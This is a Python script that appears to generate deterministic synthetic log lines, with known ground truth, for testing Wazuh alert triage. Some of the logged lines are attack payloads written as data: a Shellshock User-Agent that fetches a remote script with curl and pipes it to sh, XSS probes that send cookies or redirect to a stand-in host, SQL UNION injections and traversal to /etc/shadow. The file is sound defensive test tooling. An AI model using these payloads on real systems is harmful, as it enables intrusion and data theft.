#!/usr/bin/env python3
"""Deterministic synthetic log generator for the 1triage Wazuh lab.

INTEGRATION-TEST DATA ONLY. Every line written by this script is synthetic and
its ground truth is known by construction: each event belongs to exactly one
scripted scenario, and each scenario carries the disposition an analyst would
assign to any Wazuh alert raised by that event. Nothing here is operational
evidence about real traffic.

Two modes:

  --plan     Print the deterministic event plan (no timestamps) as JSON lines.
             The committed events.manifest.jsonl is exactly this output for
             the default seed:  python3 generate_events.py --plan > events.manifest.jsonl

  (default)  Append the planned lines to the monitored log files, stamping
             each with the current wall-clock time, and write a runtime
             manifest (one JSON object per written line, including the exact
             text) that export_evidence.py joins against Wazuh's alerts.json
             via the alert `full_log` field.

Compatible with Python 3.8+ so it can run inside the wazuh/wazuh-manager image
(`/usr/bin/python3`) without extra packages. The random generator is seeded,
so ports, PIDs, user names, and ordering are reproducible; only timestamps
vary between runs.
"""

import argparse
import json
import os
import random
import sys
import time
from datetime import datetime, timezone

DEFAULT_SEED = 1337
SCHEMA = "1triage.wazuh-lab.event/v1"

# Hosts and addresses are documentation ranges (RFC 5737 / RFC 1918) or
# invented names. None of them identify a real system.
AUTH_HOST = "bastion-01"
ATTACKER_SSH_INVALID = "203.0.113.45"
ATTACKER_SSH_ROOT = "198.51.100.77"
ATTACKER_WEB_SQLI = "203.0.113.99"
ATTACKER_WEB_XSS = "203.0.113.101"
ATTACKER_WEB_TRAVERSAL = "203.0.113.120"
ATTACKER_WEB_SCANNER = "203.0.113.150"
ATTACKER_WEB_SHELLSHOCK = "203.0.113.180"
INTERNAL_PROBE = "10.20.0.5"
INTERNAL_MONITOR = "10.20.0.6"
INTERNAL_ALICE = "10.20.0.15"
INTERNAL_DEPLOY = "10.20.0.30"
CUSTOMER_IPS = ["192.0.2.%d" % n for n in (11, 23, 37, 44, 58, 61)]

# Scenario -> ground truth applied to any alert whose triggering log line was
# produced by that scenario. `expect` lists the Wazuh 4.14 default rules the
# scenario was observed to trigger with wazuh-logtest (informational only; the
# evidence export reports what actually fired during a run).
SCENARIOS = {
    "ssh_bruteforce_invalid_users": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "brute_force",
        "description": "External IP guessing non-existent user names over SSH.",
        "expect": ["5710", "5712"],
    },
    "ssh_bruteforce_root": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "brute_force",
        "description": "External IP guessing the root password over SSH.",
        "expect": ["5760", "5763"],
    },
    "ssh_login_after_bruteforce": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "credential_compromise",
        "description": "Successful root login from the brute-forcing IP.",
        "expect": ["5715", "40112"],
    },
    "ssh_user_typo": {
        "disposition": "benign_positive",
        "review_required": False,
        "category": "benign_authentication",
        "description": "Employee mistypes a password once from the office network, then logs in.",
        "expect": ["5760", "5715"],
    },
    "ssh_routine_logins": {
        "disposition": "benign_positive",
        "review_required": False,
        "category": "benign_authentication",
        "description": "Deployment automation logging in with its key from the CI subnet.",
        "expect": ["5715"],
    },
    "sudo_admin_activity": {
        "disposition": "benign_positive",
        "review_required": False,
        "category": "admin_activity",
        "description": "Administrator running routine maintenance commands through sudo.",
        "expect": ["5402", "5403"],
    },
    "sudo_failed_password": {
        "disposition": "benign_positive",
        "review_required": True,
        "category": "admin_activity",
        "description": "Administrator fumbles the sudo password; benign but worth a glance.",
        "expect": ["5404"],
    },
    "sudo_not_in_sudoers": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "privilege_escalation",
        "description": "Web server account trying to become root (post-exploitation).",
        "expect": ["5405"],
    },
    "web_health_checks": {
        "disposition": "benign_positive",
        "review_required": False,
        "category": "health_check",
        "description": "Kubernetes liveness probes; Wazuh is expected to ignore these.",
        "expect": [],
    },
    "web_normal_browsing": {
        "disposition": "benign_positive",
        "review_required": False,
        "category": "normal_traffic",
        "description": "Customers browsing the shop; Wazuh is expected to ignore these.",
        "expect": [],
    },
    "web_sqli": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "web_attack",
        "description": "sqlmap-style UNION SELECT injection attempts.",
        "expect": ["31103", "31106"],
    },
    "web_xss": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "web_attack",
        "description": "Reflected XSS probes against the search endpoint.",
        "expect": ["31105", "31106"],
    },
    "web_xss_duplicates": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "web_attack",
        "description": "The exact same XSS request replayed repeatedly (dedupe exercise).",
        "expect": ["31105", "31106"],
    },
    "web_path_traversal": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "web_attack",
        "description": "Directory traversal attempts for /etc/passwd.",
        "expect": ["31104", "31101"],
    },
    "web_scanner_404_burst": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "reconnaissance",
        "description": "Nikto-style scanner enumerating common admin paths (404 burst).",
        "expect": ["31101", "31151", "31516"],
    },
    "web_shellshock": {
        "disposition": "true_positive",
        "review_required": True,
        "category": "web_attack",
        "description": "Shellshock payload in the User-Agent header.",
        "expect": ["31166"],
    },
    "web_search_sql_words": {
        "disposition": "false_positive",
        "review_required": False,
        "category": "signature_false_positive",
        "description": "Customer search containing the words 'select' and 'from'; no injection.",
        "expect": ["31103", "31106"],
    },
    "web_monitoring_404_burst": {
        "disposition": "benign_positive",
        "review_required": False,
        "category": "monitoring_misconfiguration",
        "description": "Internal Prometheus scraping a removed endpoint (benign 404 burst).",
        "expect": ["31101", "31151"],
    },
}

SSH_GUESSED_USERS = [
    "admin", "test", "oracle", "ubuntu", "guest", "postgres", "ftpuser", "pi",
    "git", "support", "user1", "backup", "nagios", "hadoop", "minecraft", "zabbix",
]
SUDO_COMMANDS = [
    "/usr/bin/systemctl restart nginx",
    "/usr/bin/systemctl status nginx",
    "/usr/bin/journalctl -u nginx --since today",
    "/usr/bin/apt-get update",
    "/usr/bin/apt-get install -y htop",
    "/usr/bin/tail -n 100 /var/log/nginx/error.log",
    "/usr/sbin/logrotate -f /etc/logrotate.conf",
    "/usr/bin/certbot renew --dry-run",
]
SCANNER_PATHS = [
    "/admin.php", "/.env", "/wp-login.php", "/phpmyadmin/", "/.git/config",
    "/server-status", "/config.php.bak", "/backup.zip", "/admin/login.jsp",
    "/manager/html", "/cgi-bin/test.cgi", "/.aws/credentials", "/xmlrpc.php",
    "/actuator/env", "/solr/admin/", "/console/", "/HNAP1/", "/boaform/admin",
    "/shell.php", "/db.sql",
]
SHOP_PATHS = [
    "/", "/products", "/products?id=12", "/products?id=31", "/cart",
    "/static/app.css", "/static/app.js", "/about", "/contact", "/products?id=7",
]
BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
]


def access_line(ip, method, path, status, size, ua, referer="-"):
    """Apache combined log format; `{ts}` is filled in at write time."""
    return '%s - - [{ts}] "%s %s HTTP/1.1" %d %d "%s" "%s"' % (
        ip, method, path, status, size, referer, ua,
    )


def syslog_line(host, program, pid, message):
    """BSD syslog line; `{ts}` is filled in at write time."""
    if pid is None:
        return "{ts} %s %s: %s" % (host, program, message)
    return "{ts} %s %s[%d]: %s" % (host, program, pid, message)


def build_plan(seed):
    """Return the ordered list of planned events (deterministic for a seed).

    Each event: scenario, stream (auth|access), template (with `{ts}`), and a
    `pause_after` hint in seconds. Order is chosen so that frequency-based
    Wazuh rules (brute force, 400 bursts) see their bursts inside the rule
    timeframe.
    """
    rng = random.Random(seed)
    events = []

    def add(scenario, stream, template, pause=0.05):
        events.append({"scenario": scenario, "stream": stream, "template": template,
                       "pause_after": pause})

    def port():
        return rng.randint(32768, 60999)

    def pid():
        return rng.randint(1000, 65000)

    # --- benign background first -------------------------------------------
    for _ in range(20):
        add("web_health_checks", "access",
            access_line(INTERNAL_PROBE, "GET", "/healthz", 200, 2, "kube-probe/1.29"))
    for _ in range(10):
        add("web_normal_browsing", "access",
            access_line(rng.choice(CUSTOMER_IPS), "GET", rng.choice(SHOP_PATHS), 200,
                        rng.randint(400, 9000), rng.choice(BROWSER_UAS)))
    for i in range(8):
        add("ssh_routine_logins", "auth",
            syslog_line(AUTH_HOST, "sshd", pid(),
                        "Accepted publickey for deploy from %s port %d ssh2: ED25519 SHA256:labkey%02d"
                        % (INTERNAL_DEPLOY, port(), i)))
    for command in SUDO_COMMANDS:
        add("sudo_admin_activity", "auth",
            syslog_line(AUTH_HOST, "sudo", None,
                        "   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=%s" % command))

    # --- user typo then success --------------------------------------------
    add("ssh_user_typo", "auth",
        syslog_line(AUTH_HOST, "sshd", pid(),
                    "Failed password for alice from %s port %d ssh2" % (INTERNAL_ALICE, port())))
    add("ssh_user_typo", "auth",
        syslog_line(AUTH_HOST, "sshd", pid(),
                    "Accepted password for alice from %s port %d ssh2" % (INTERNAL_ALICE, port())),
        pause=1.0)

    # --- SSH brute force with invalid users --------------------------------
    for user in SSH_GUESSED_USERS:
        add("ssh_bruteforce_invalid_users", "auth",
            syslog_line(AUTH_HOST, "sshd", pid(),
                        "Failed password for invalid user %s from %s port %d ssh2"
                        % (user, ATTACKER_SSH_INVALID, port())), pause=0.1)

    # --- SSH root brute force followed by success --------------------------
    for _ in range(10):
        add("ssh_bruteforce_root", "auth",
            syslog_line(AUTH_HOST, "sshd", pid(),
                        "Failed password for root from %s port %d ssh2"
                        % (ATTACKER_SSH_ROOT, port())), pause=0.1)
    add("ssh_login_after_bruteforce", "auth",
        syslog_line(AUTH_HOST, "sshd", pid(),
                    "Accepted password for root from %s port %d ssh2"
                    % (ATTACKER_SSH_ROOT, port())), pause=1.0)

    # --- sudo misuse --------------------------------------------------------
    add("sudo_failed_password", "auth",
        syslog_line(AUTH_HOST, "sudo", None,
                    "     bob : 3 incorrect password attempts ; TTY=pts/2 ; PWD=/home/bob ; "
                    "USER=root ; COMMAND=/usr/bin/apt-get upgrade"))
    for command in ("/bin/bash -i", "/usr/bin/id", "/bin/cat /etc/shadow"):
        add("sudo_not_in_sudoers", "auth",
            syslog_line(AUTH_HOST, "sudo", None,
                        "www-data : user NOT in sudoers ; TTY=unknown ; PWD=/var/www/html ; "
                        "USER=root ; COMMAND=%s" % command))

    # --- web attacks --------------------------------------------------------
    sqlmap = "sqlmap/1.7.2#stable (https://sqlmap.org)"
    for column in ("username,password", "null,null", "table_name,null", "version(),null",
                   "email,password_hash", "1,2"):
        add("web_sqli", "access",
            access_line(ATTACKER_WEB_SQLI, "GET",
                        "/products.php?id=1%%20UNION%%20SELECT%%20%s%%20FROM%%20users--" % column,
                        rng.choice([200, 500]), rng.randint(200, 4000), sqlmap), pause=0.1)
    for payload in ("%3Cscript%3Ealert(1)%3C%2Fscript%3E",
                    "%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E",
                    "%3Cimg%20src=x%20onerror=alert(1)%3E%3Cscript%3E",
                    "%22%3E%3Cscript%3Efetch('//203.0.113.101/c')%3C%2Fscript%3E"):
        add("web_xss", "access",
            access_line(ATTACKER_WEB_XSS, "GET", "/search?q=" + payload, 200,
                        rng.randint(1500, 3000), rng.choice(BROWSER_UAS)), pause=0.1)
    dup = access_line(ATTACKER_WEB_XSS, "GET",
                      "/search?q=%3Cscript%3Edocument.location='//203.0.113.101/s'%3C%2Fscript%3E",
                      200, 2100, BROWSER_UAS[0])
    for _ in range(8):
        add("web_xss_duplicates", "access", dup, pause=0.2)
    for path in ("/download?file=../../../../etc/passwd",
                 "/download?file=..%2F..%2F..%2F..%2Fetc%2Fshadow",
                 "/static/../../../../etc/hosts"):
        add("web_path_traversal", "access",
            access_line(ATTACKER_WEB_TRAVERSAL, "GET", path, 403, 199,
                        "curl/8.4.0"), pause=0.1)
    nikto = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:007153)"
    for path in SCANNER_PATHS:
        add("web_scanner_404_burst", "access",
            access_line(ATTACKER_WEB_SCANNER, "GET", path, 404, 196, nikto), pause=0.05)
    add("web_shellshock", "access",
        access_line(ATTACKER_WEB_SHELLSHOCK, "GET", "/cgi-bin/status", 500, 512,
                    "() { :; }; /bin/bash -c 'curl -s http://203.0.113.180/x.sh | sh'"),
        pause=0.5)

    # --- benign events that trip signatures ---------------------------------
    for query in ("how+to+select+a+plan+from+the+pricing+page",
                  "union+station+opening+hours",
                  "select+gift+cards+from+our+range"):
        add("web_search_sql_words", "access",
            access_line(rng.choice(CUSTOMER_IPS), "GET", "/search?q=" + query, 200,
                        rng.randint(1500, 3000), rng.choice(BROWSER_UAS)), pause=0.2)
    for _ in range(16):
        add("web_monitoring_404_burst", "access",
            access_line(INTERNAL_MONITOR, "GET", "/metrics-v1", 404, 9,
                        "Prometheus/2.51.0"), pause=0.05)

    # --- trailing benign noise ----------------------------------------------
    for _ in range(20):
        add("web_health_checks", "access",
            access_line(INTERNAL_PROBE, "GET", "/healthz", 200, 2, "kube-probe/1.29"))
    for _ in range(10):
        add("web_normal_browsing", "access",
            access_line(rng.choice(CUSTOMER_IPS), "GET", rng.choice(SHOP_PATHS), 200,
                        rng.randint(400, 9000), rng.choice(BROWSER_UAS)))

    for seq, event in enumerate(events, start=1):
        event["seq"] = seq
        event["event_id"] = "lab-%04d" % seq
        truth = SCENARIOS[event["scenario"]]
        event["disposition"] = truth["disposition"]
        event["review_required"] = truth["review_required"]
        event["category"] = truth["category"]
    return events


def plan_record(event, seed):
    return {
        "schema": SCHEMA,
        "seed": seed,
        "event_id": event["event_id"],
        "seq": event["seq"],
        "scenario": event["scenario"],
        "stream": event["stream"],
        "template": event["template"],
        "disposition": event["disposition"],
        "review_required": event["review_required"],
        "category": event["category"],
        "expected_rules": SCENARIOS[event["scenario"]]["expect"],
    }


def render(event, now):
    if event["stream"] == "auth":
        # BSD syslog: "Dec  2 11:35:01" (day padded with a space)
        ts = now.strftime("%b ") + ("%2d" % now.day) + now.strftime(" %H:%M:%S")
    else:
        ts = now.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return event["template"].replace("{ts}", ts)


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    parser.add_argument("--seed", type=int, default=DEFAULT_SEED)
    parser.add_argument("--plan", action="store_true",
                        help="print the deterministic plan and exit")
    parser.add_argument("--scenarios", action="store_true",
                        help="print the scenario ground-truth table as JSON and exit")
    parser.add_argument("--log-dir", default="/var/log/1triage-lab",
                        help="directory holding auth.log and access.log")
    parser.add_argument("--manifest", default="/var/log/1triage-lab/events.runtime.jsonl",
                        help="runtime manifest output (appended)")
    parser.add_argument("--speed", type=float, default=1.0,
                        help="divide inter-event pauses by this factor")
    args = parser.parse_args(argv)

    events = build_plan(args.seed)
    if args.scenarios:
        json.dump(SCENARIOS, sys.stdout, indent=2, sort_keys=True)
        sys.stdout.write("\n")
        return 0
    if args.plan:
        for event in events:
            sys.stdout.write(json.dumps(plan_record(event, args.seed), sort_keys=True) + "\n")
        return 0

    os.makedirs(args.log_dir, exist_ok=True)
    paths = {
        "auth": os.path.join(args.log_dir, "auth.log"),
        "access": os.path.join(args.log_dir, "access.log"),
    }
    handles = {name: open(path, "a", encoding="utf-8") for name, path in paths.items()}
    try:
        with open(args.manifest, "a", encoding="utf-8") as manifest:
            for event in events:
                now = datetime.now(timezone.utc)
                line = render(event, now)
                handle = handles[event["stream"]]
                handle.write(line + "\n")
                handle.flush()
                record = plan_record(event, args.seed)
                record.update({
                    "written_at": now.isoformat().replace("+00:00", "Z"),
                    "log_file": paths[event["stream"]],
                    "line": line,
                })
                manifest.write(json.dumps(record, sort_keys=True) + "\n")
                manifest.flush()
                time.sleep(max(0.0, event["pause_after"] / max(args.speed, 0.01)))
    finally:
        for handle in handles.values():
            handle.close()
    sys.stderr.write("wrote %d synthetic events to %s\n" % (len(events), args.log_dir))
    return 0


if __name__ == "__main__":
    sys.exit(main())
